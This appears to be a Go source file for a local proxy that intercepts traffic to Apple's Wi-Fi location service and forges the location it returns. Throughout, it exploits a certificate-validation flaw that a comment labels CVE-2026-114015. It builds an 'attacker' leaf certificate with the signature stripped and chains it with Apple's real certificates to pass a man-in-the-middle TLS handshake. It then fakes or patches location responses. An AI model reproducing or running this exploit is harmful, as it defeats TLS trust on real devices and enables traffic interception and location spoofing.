package main

import (
	"bufio"
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"math"
	"math/big"
	mathrand "math/rand"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"
)

var wlocHosts = map[string]bool{
	"gs-loc.apple.com":    true,
	"gs-loc-cn.apple.com": true,
}

func normalizeHost(h string) string {
	return strings.ToLower(strings.TrimSuffix(strings.TrimSpace(h), "."))
}

func hostOnly(h string) string {
	h = strings.TrimSpace(h)
	if host, _, err := net.SplitHostPort(h); err == nil {
		return host
	}
	return strings.Trim(h, "[]")
}

func isWlocHost(host string) bool {
	return wlocHosts[normalizeHost(host)]
}

func isWLocPath(path string) bool {
	return path == "/clls/wloc" || strings.HasPrefix(path, "/clls/wloc?")
}

func randFloat() float64 {
	return mathrand.Float64()
}

// ---- target state (set from Swift) ----

type targetState struct {
	Enabled            bool
	Latitude           float64
	Longitude          float64
	HorizontalAccuracy float64
	VerticalAccuracy   float64
	Altitude           float64
}

// coords is the target shape expected by patcher.go.
type coords struct {
	Longitude      float64
	Latitude       float64
	Accuracy       int
	RandomRadius   float64
	RandomDistance float64
}

var (
	targetMu      sync.RWMutex
	currentTarget targetState
)

func setTarget(t targetState) {
	targetMu.Lock()
	currentTarget = t
	targetMu.Unlock()
	infof("[wloc-mitm] target enabled=%v lat=%.6f lon=%.6f hAcc=%.0f vAcc=%.0f alt=%.0f",
		t.Enabled, t.Latitude, t.Longitude, t.HorizontalAccuracy, t.VerticalAccuracy, t.Altitude)
}

func getTarget() targetState {
	targetMu.RLock()
	t := currentTarget
	targetMu.RUnlock()
	return t
}

// ---- real Apple chain cache ----

type pinKey struct{}

type chainEntry struct {
	chain   [][]byte
	fetched time.Time
}

type chainCache struct {
	mu      sync.Mutex
	entries map[string]chainEntry
	ttl     time.Duration
}

func newChainCache() *chainCache {
	return &chainCache{entries: make(map[string]chainEntry), ttl: 6 * time.Hour}
}

func (c *chainCache) get(host string) ([][]byte, error) {
	host = normalizeHost(host)
	c.mu.Lock()
	if e, ok := c.entries[host]; ok && time.Since(e.fetched) < c.ttl {
		c.mu.Unlock()
		return e.chain, nil
	}
	c.mu.Unlock()

	chain, err := fetchChain(host)
	if err != nil {
		return nil, err
	}
	c.mu.Lock()
	c.entries[host] = chainEntry{chain: chain, fetched: time.Now()}
	c.mu.Unlock()
	infof("[chain] fetched %d real certificate(s) for %s", len(chain), host)
	return chain, nil
}

func fetchChain(host string) ([][]byte, error) {
	dialer := &net.Dialer{Timeout: 10 * time.Second}
	cfg := &tls.Config{
		ServerName:         host,
		InsecureSkipVerify: true,
		NextProtos:         []string{"h2", "http/1.1"},
		MinVersion:         tls.VersionTLS12,
	}
	conn, err := tls.DialWithDialer(dialer, "tcp", net.JoinHostPort(host, "443"), cfg)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

// ---- CVE-2026-114015 malformed leaf ----

func generateAttacker() (tls.Certificate, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return tls.Certificate{}, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "wloc-mitm attacker"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	leaf, err := malformedLeaf(der)
	if err != nil {
		return tls.Certificate{}, err
	}
	return tls.Certificate{Certificate: [][]byte{leaf}, PrivateKey: key}, nil
}

// malformedLeaf keeps only the TBSCertificate inside the outer SEQUENCE,
// dropping signatureAlgorithm and signatureValue (CVE-2026-114015).
func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

// ---- net helpers ----

type prefixConn struct {
	net.Conn
	prefix []byte
}

func (c *prefixConn) Read(p []byte) (int, error) {
	if len(c.prefix) > 0 {
		n := copy(p, c.prefix)
		c.prefix = c.prefix[n:]
		return n, nil
	}
	return c.Conn.Read(p)
}

type chanListener struct {
	conns  chan net.Conn
	addr   net.Addr
	closed chan struct{}
	once   sync.Once
}

func newChanListener(addr net.Addr) *chanListener {
	return &chanListener{conns: make(chan net.Conn), addr: addr, closed: make(chan struct{})}
}

func (l *chanListener) Accept() (net.Conn, error) {
	select {
	case c := <-l.conns:
		return c, nil
	case <-l.closed:
		return nil, net.ErrClosed
	}
}

func (l *chanListener) Close() error {
	l.once.Do(func() { close(l.closed) })
	return nil
}

func (l *chanListener) Addr() net.Addr { return l.addr }

// ---- proxy ----

type proxy struct {
	attacker tls.Certificate
	chains   *chainCache
	client   *http.Client
	httpSrv  *http.Server
	chanL    *chanListener
}

func newProxy() (*proxy, error) {
	attacker, err := generateAttacker()
	if err != nil {
		return nil, err
	}
	tr := &http.Transport{
		Proxy:                 nil,
		ForceAttemptHTTP2:     true,
		MaxIdleConns:          16,
		MaxIdleConnsPerHost:   4,
		IdleConnTimeout:       60 * time.Second,
		TLSHandshakeTimeout:   10 * time.Second,
		ExpectContinueTimeout: 1 * time.Second,
		TLSClientConfig:       &tls.Config{MinVersion: tls.VersionTLS12},
	}
	p := &proxy{
		attacker: attacker,
		chains:   newChainCache(),
		client:   &http.Client{Transport: tr},
	}
	p.chanL = newChanListener(nil)
	p.httpSrv = &http.Server{
		Handler:           http.HandlerFunc(p.serveHTTP),
		ReadHeaderTimeout: 15 * time.Second,
	}
	return p, nil
}

type mitmInstance struct {
	proxy *proxy
	ln    net.Listener
	done  chan struct{}
}

var (
	serverMu     sync.Mutex
	activeServer *mitmInstance
)

func startMitm(port int) error {
	stopMitm()
	p, err := newProxy()
	if err != nil {
		return err
	}
	ln, err := net.Listen("tcp4", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		return err
	}
	p.chanL.addr = ln.Addr()
	inst := &mitmInstance{proxy: p, ln: ln, done: make(chan struct{})}
	serverMu.Lock()
	activeServer = inst
	serverMu.Unlock()
	go func() {
		p.Serve(ln)
		close(inst.done)
	}()
	return nil
}

func stopMitm() {
	serverMu.Lock()
	inst := activeServer
	activeServer = nil
	serverMu.Unlock()
	if inst == nil {
		return
	}
	_ = inst.ln.Close()
	_ = inst.proxy.chanL.Close()
	_ = inst.proxy.httpSrv.Close()
	<-inst.done
}

func (p *proxy) Serve(ln net.Listener) {
	go func() {
		if err := p.httpSrv.Serve(p.chanL); err != nil && !errors.Is(err, http.ErrServerClosed) {
			errorf("[mitm] http server: %v", err)
		}
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return
			}
			errorf("accept: %v", err)
			continue
		}
		go p.handleClient(conn)
	}
}

func readRequestLine(br *bufio.Reader) (string, error) {
	line, err := br.ReadString('\n')
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(line), nil
}

func drainHeaders(br *bufio.Reader) error {
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			return err
		}
		if strings.TrimSpace(line) == "" {
			return nil
		}
	}
}

func splitTarget(target string) (string, string, error) {
	if host, port, err := net.SplitHostPort(target); err == nil {
		if host == "" {
			return "", "", errors.New("empty host")
		}
		if port == "" {
			port = "443"
		}
		return host, port, nil
	}
	host := strings.Trim(target, "[]")
	if host == "" {
		return "", "", errors.New("empty host")
	}
	return host, "443", nil
}

func (p *proxy) handleClient(conn net.Conn) {
	debugf("[proxy] accepted %s", conn.RemoteAddr())
	connClosed := false
	defer func() {
		if !connClosed {
			conn.Close()
		}
	}()
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))
	br := bufio.NewReader(conn)
	reqLine, err := readRequestLine(br)
	if err != nil {
		return
	}
	fields := strings.Fields(reqLine)
	if len(fields) < 2 {
		return
	}
	if !strings.EqualFold(fields[0], "CONNECT") {
		_, _ = io.WriteString(conn, "HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n")
		return
	}
	target := fields[1]
	host, port, err := splitTarget(target)
	if err != nil {
		_, _ = io.WriteString(conn, "HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n")
		return
	}
	if err := drainHeaders(br); err != nil {
		return
	}
	host = normalizeHost(host)
	if isWlocHost(host) && port == "443" {
		if _, err := p.chains.get(host); err != nil {
			errorf("[mitm] CONNECT %s: fetch origin chain failed: %v", host, err)
			_, _ = io.WriteString(conn, "HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n")
			return
		}
		if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
			return
		}
		raw := net.Conn(conn)
		if br.Buffered() > 0 {
			prefix := make([]byte, br.Buffered())
			if _, err := io.ReadFull(br, prefix); err != nil {
				return
			}
			raw = &prefixConn{Conn: conn, prefix: prefix}
		}
		_ = conn.SetDeadline(time.Time{})
		connClosed = true
		p.mitmConn(raw, host)
		return
	}
	// Non-target host: plain TCP tunnel.
	upstream, err := net.DialTimeout("tcp", net.JoinHostPort(host, port), 10*time.Second)
	if err != nil {
		debugf("[proxy] dial %s:%s: %v", host, port, err)
		_, _ = io.WriteString(conn, "HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n")
		return
	}
	if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
		upstream.Close()
		return
	}
	_ = conn.SetDeadline(time.Time{})
	clientConn := net.Conn(conn)
	if br.Buffered() > 0 {
		prefix := make([]byte, br.Buffered())
		if _, err := io.ReadFull(br, prefix); err != nil {
			upstream.Close()
			return
		}
		clientConn = &prefixConn{Conn: conn, prefix: prefix}
	}
	go func() {
		_, _ = io.Copy(upstream, clientConn)
		upstream.Close()
		conn.Close()
	}()
	_, _ = io.Copy(clientConn, upstream)
	upstream.Close()
	conn.Close()
}

var hopHeaders = []string{
	"Connection",
	"Proxy-Connection",
	"Keep-Alive",
	"Proxy-Authenticate",
	"Proxy-Authorization",
	"Te",
	"Trailer",
	"Transfer-Encoding",
	"Upgrade",
}

func removeHopHeaders(h http.Header) {
	for _, v := range h.Values("Connection") {
		for _, f := range strings.Split(v, ",") {
			if name := strings.TrimSpace(f); name != "" {
				h.Del(name)
			}
		}
	}
	for _, k := range hopHeaders {
		h.Del(k)
	}
}

func copyHeader(dst, src http.Header) {
	for k, vv := range src {
		for _, v := range vv {
			dst.Add(k, v)
		}
	}
}

func makeUpstreamRequest(r *http.Request, host string) *http.Request {
	outURL := *r.URL
	outURL.Scheme = "https"
	if r.Host != "" {
		outURL.Host = r.Host
	} else {
		outURL.Host = host
	}
	outReq := r.Clone(r.Context())
	outReq.URL = &outURL
	outReq.RequestURI = ""
	outReq.Host = r.Host
	if outReq.Host == "" {
		outReq.Host = host
	}
	removeHopHeaders(outReq.Header)
	return outReq
}

func (p *proxy) serveHTTP(w http.ResponseWriter, r *http.Request) {
	host := normalizeHost(hostOnly(r.Host))
	if host == "" {
		host = normalizeHost(hostOnly(r.URL.Host))
	}
	if !isWlocHost(host) {
		http.Error(w, "wloc-mitm: unexpected host "+host, http.StatusBadGateway)
		return
	}
	tgt := getTarget()
	if isWLocPath(r.URL.Path) {
		body, err := io.ReadAll(io.LimitReader(r.Body, 8<<20))
		if err != nil {
			errorf("[wloc] read request body %s%s: %v", host, r.URL.Path, err)
			http.Error(w, "wloc-mitm: read request error", http.StatusBadRequest)
			return
		}
		_ = r.Body.Close()
		if tgt.Enabled {
			resp, err := buildSyntheticWLocResponse(body, tgt)
			if err == nil {
				infof("[wloc] synthetic response %s%s request=%d response=%d lat=%.6f lon=%.6f", host, r.URL.Path, len(body), len(resp), tgt.Latitude, tgt.Longitude)
				w.Header().Set("Content-Type", "application/x-www-form-urlencoded")
				w.Header().Set("Content-Length", strconv.Itoa(len(resp)))
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write(resp)
				return
			}
			warnf("[wloc] synthetic failed %s%s: %v (trying upstream)", host, r.URL.Path, err)
		} else {
			infof("[wloc] no target set, forwarding %s%s upstream", host, r.URL.Path)
		}
		// Fallback / passthrough: forward the original request body upstream.
		outReq := makeUpstreamRequest(r, host)
		outReq.Body = io.NopCloser(bytes.NewReader(body))
		outReq.ContentLength = int64(len(body))
		resp, err := p.client.Transport.RoundTrip(outReq)
		if err != nil {
			errorf("[upstream] %s %s%s: %v", r.Method, host, r.URL.Path, err)
			http.Error(w, "wloc-mitm: upstream error", http.StatusBadGateway)
			return
		}
		defer resp.Body.Close()
		upBody, err := io.ReadAll(io.LimitReader(resp.Body, 32<<20))
		if err != nil {
			errorf("[wloc] read upstream body %s%s: %v", host, r.URL.Path, err)
			http.Error(w, "wloc-mitm: read upstream error", http.StatusBadGateway)
			return
		}
		outBody := upBody
		patched := false
		if tgt.Enabled {
			data, st, err := patchWlocBody(upBody, coords{
				Longitude:    tgt.Longitude,
				Latitude:     tgt.Latitude,
				Accuracy:     int(math.Round(tgt.HorizontalAccuracy)),
				RandomRadius: 0,
			})
			if err == nil {
				outBody = data
				patched = true
				infof("[wloc] patched upstream %s%s locations=%d wifi=%d cell=%d skipped=%d (%d -> %d bytes)",
					host, r.URL.Path, st.locations, st.wifi, st.cell, st.skipped, len(upBody), len(outBody))
			} else {
				warnf("[wloc] upstream patch failed %s%s: %v (passing through)", host, r.URL.Path, err)
			}
		}
		copyHeader(w.Header(), resp.Header)
		removeHopHeaders(w.Header())
		if patched {
			w.Header().Del("Content-Encoding")
			w.Header().Set("Content-Length", strconv.Itoa(len(outBody)))
			w.WriteHeader(http.StatusOK)
		} else {
			w.WriteHeader(resp.StatusCode)
		}
		_, _ = w.Write(outBody)
		return
	}
	// Other gs-loc paths: transparent upstream forward.
	outReq := makeUpstreamRequest(r, host)
	resp, err := p.client.Transport.RoundTrip(outReq)
	if err != nil {
		errorf("[upstream] %s %s%s: %v", r.Method, host, r.URL.Path, err)
		http.Error(w, "wloc-mitm: upstream error", http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	copyHeader(w.Header(), resp.Header)
	removeHopHeaders(w.Header())
	w.WriteHeader(resp.StatusCode)
	_, _ = io.Copy(w, resp.Body)
}

func (p *proxy) mitmConn(raw net.Conn, connectHost string) {
	cfg := &tls.Config{
		MinVersion: tls.VersionTLS12,
		NextProtos: []string{"h2", "http/1.1"},
		GetCertificate: func(hello *tls.ClientHelloInfo) (*tls.Certificate, error) {
			host := normalizeHost(hello.ServerName)
			if host == "" {
				host = connectHost
			}
			if !isWlocHost(host) {
				return nil, fmt.Errorf("unexpected SNI %q", host)
			}
			chain, err := p.chains.get(host)
			if err != nil {
				return nil, err
			}
			certs := make([][]byte, 0, 1+len(chain))
			certs = append(certs, p.attacker.Certificate[0])
			certs = append(certs, chain...)
			return &tls.Certificate{Certificate: certs, PrivateKey: p.attacker.PrivateKey}, nil
		},
	}
	tlsConn := tls.Server(raw, cfg)
	_ = raw.SetDeadline(time.Now().Add(20 * time.Second))
	if err := tlsConn.Handshake(); err != nil {
		warnf("[mitm] TLS handshake failed (%s): %v", connectHost, err)
		raw.Close()
		return
	}
	_ = raw.SetDeadline(time.Time{})
	state := tlsConn.ConnectionState()
	infof("[mitm] %s TLS ok: %s / %s / alpn=%q", connectHost,
		tls.VersionName(state.Version), tls.CipherSuiteName(state.CipherSuite), state.NegotiatedProtocol)
	select {
	case p.chanL.conns <- tlsConn:
	case <-p.chanL.closed:
		tlsConn.Close()
	}
}

// keep binary imported for potential future use; also used by synthetic header handling.
var _ = binary.BigEndian
